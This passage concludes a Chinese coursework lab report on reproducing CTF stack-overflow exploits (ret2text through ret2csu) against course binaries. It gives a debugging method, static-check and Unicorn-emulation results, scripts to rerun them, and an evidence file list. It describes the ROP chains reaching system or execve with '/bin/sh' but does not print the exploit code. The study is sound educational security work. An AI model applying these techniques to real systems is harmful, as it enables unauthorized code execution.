整个复现过程基本围绕“先确定地址来源，再设计栈布局”展开。用到的每个地址都尽量从 ELF 中解析得到，与具体题目绑定的 gadget 则用断言固定下来，这样换了二进制或者点到同名但编译方式不同的题目时，脚本会在开始运行前就报错，而不是继续沿用旧地址。实际调试当中遇到的几次失败也说明，崩溃不一定来自偏移写错：ret2csu 的同名题目地址不一致、旧脚本里 Python 2 的字符串类型、ret2libc3 经 `_start` 与 `main` 二次进入时的栈对齐差异，都属于条件层面的问题，需要单独确认才能定位。

多阶段题目适合分层验证。先确认偏移和单步控制流，再判断泄漏值是否合理（例如 libc 基址是否按 `0x1000` 对齐），最后才执行完整链。每个阶段打印出来的寄存器和地址，是区分“payload 写错”和“环境不一致”的主要依据。ret2shellcode 就是一个典型例子：同一份 payload 在旧内核上能够执行，在新内核上可能直接 SIGSEGV，原因在于 `READ_IMPLIES_EXEC` 的适用范围变了，而不是 payload 本身写错了。

结果的可重复性同样重要。二进制、libc、源码和哈希固定下来，日志按题目分开保存，验证判据统一为输出里是否出现 `ROP_OK`，而不是进程是否还活着。这样隔几天重新跑一遍，也能得到同样的结论。

# 8 实验结果与证据清单

## 8.1 已完成的静态检查

- 7 个目标均为预期 x86／x86-64 ELF，格式与架构由 ELF 头直接确认；
- 7 份 EXP 已通过 Python 3 语法编译检查；
- ret2text 目标 `0x0804863a`、ret2shellcode 的 `buf2=0x0804a080` 已核对；
- ret2syscall 四类关键地址与课件一致；
- ret2libc1／2／3 的 PLT／GOT 和主要符号已核对；
- HITCON level5 的 CSU 两段地址和指令已核对；
- 所有脚本均具备 `TEST=1` 自动运行检查接口。

为了让报告中的每个地址都能被复核，`gen_evidence.py` 直接从二进制重新解析保护机制、段权限、PLT／GOT、符号、字符串与 gadget（并统一清洗 ANSI 终端控制转义符），并用 capstone 生成反汇编写入 `ex2A_src/evidence/`。`ex2A_src/static_check.py` 将这些静态核验打包进 `ex2A_src` 内部（根目录 `static_verify.py` 直接复用它），与 7 份脚本的 `DRY_RUN=1` 校验一起并入 `run_emulation.sh` 自动化流水线，确保代码脱离仓库单独打包后依然可一键自检。

## 8.2 Mac 自动化校验与 Unicorn 动态模拟结果

在 macOS 主机执行 `bash run_emulation.sh` 可自动完成**静态断言 (`results_mac/static_check.log`) + 7 题 `DRY_RUN=1` (`results_mac/dry_run.log`) + 7 题 Unicorn CPU 指令模拟 (`results_mac/*.log`)** 全部复测。复测脚本采用“失败不中断、逐题留日志、最后汇总”机制，单题失败不会掩盖其余结果。

| 题目 | CPU 动态模拟结果 | 证据文件 |
|---|---|---|
| ret2text | 到达 system，参数为 /bin/sh | `results_mac/ret2text.log` |
| ret2shellcode | shellcode 到达 int 0x80，eax=11，ecx=edx=0 | `results_mac/ret2shellcode.log` |
| ret2syscall | 完整 ROP 链到达 int 0x80，四个寄存器及字符串正确 | `results_mac/ret2syscall.log` |
| ret2libc1 | system@plt 收到正确的 /bin/sh 地址 | `results_mac/ret2libc1.log` |
| ret2libc2 | 两次 gets 完成，system 收到含 /bin/sh 的 buf2 | `results_mac/ret2libc2.log` |
| ret2libc3 | _start 重启、两阶段 112 字节链、基址计算和干净退出通过 | `results_mac/ret2libc3.log` |
| ret2csu | write 泄漏、bss 写入、execve 三阶段全部通过 | `results_mac/ret2csu.log` |

这些日志是 CPU 指令级动态证据，校验控制流、寄存器与参数，不涉及真实内核 shell 执行。

## 8.3 可选的真实内核复跑

在具备 32 位运行库的 x86_64 Linux 上，以下两条命令即可完成端到端验证，输出写入 `results_linux/`：

```bash
cd ex2A_src
bash setup_ubuntu.sh     # 安装 python3、binutils、gcc-multilib、libc6-i386 等
bash run_all.sh          # 逐题执行 exploit.py TEST=1，失败不中断并汇总
```

`run_all.sh` 以输出中是否出现 `ROP_OK` 判定成功，而不是仅看进程是否存活。若某题失败，日志中会保留完整的 pwntools 输出、接收到的原始字节和断言信息，便于区分“环境差异”（如 ret2shellcode 的内核策略、libc 版本不匹配）与“payload 错误”（如偏移或多阶段同步问题）。

## 8.4 证据文件清单

| 文件 | 内容 |
|---|---|
| `evidence/ret2text.txt` | checksec、段表、`secure()` 反汇编、入口地址 |
| `evidence/ret2shellcode.txt` | `buf2` 地址、`PT_LOAD` 与 `PT_GNU_STACK` 权限对照 |
| `evidence/ret2syscall.txt` | 三段 gadget、`int 0x80`、`/bin/sh` 地址 |
| `evidence/ret2libc1.txt` | `system@plt`、`/bin/sh` 字符串 |
| `evidence/ret2libc2.txt` | `gets@plt`、`system@plt`、`pop ebx ; ret`、`buf2` |
| `evidence/ret2libc3.txt` | `puts@plt`、`__libc_start_main@got`、`_start` |
| `evidence/ret2csu.txt` | CSU 完整反汇编、两段 gadget、bss 与 GOT 地址 |
| `results_mac/static_check.log` | `static_check.py` 静态 ELF/符号/gadget 全量核验输出 |
| `results_mac/dry_run.log` | 7 题脚本在 `DRY_RUN=1` 模式下的载荷与 libc 解析自检结果 |
| `results_mac/*.log` | 7 题 Unicorn CPU 控制流模拟结果 |

所有证据都能用 `python3 gen_evidence.py` 与 `bash run_emulation.sh` 原样重建，不依赖截图或手工记录。

# 参考资料

[1] 刘鹏：《软件与系统安全》实验 2A & 2B 讲解，2026。  
[2] CTF-wiki：基本 ROP，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/ 。  
[3] CTF-wiki：中级 ROP——ret2csu，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/ 。  
[4] ctf-wiki/ctf-challenges：课堂例题及 HITCON level5 原始材料，https://github.com/ctf-wiki/ctf-challenges 。  
[5] pwntools 文档，https://docs.pwntools.com/ 。
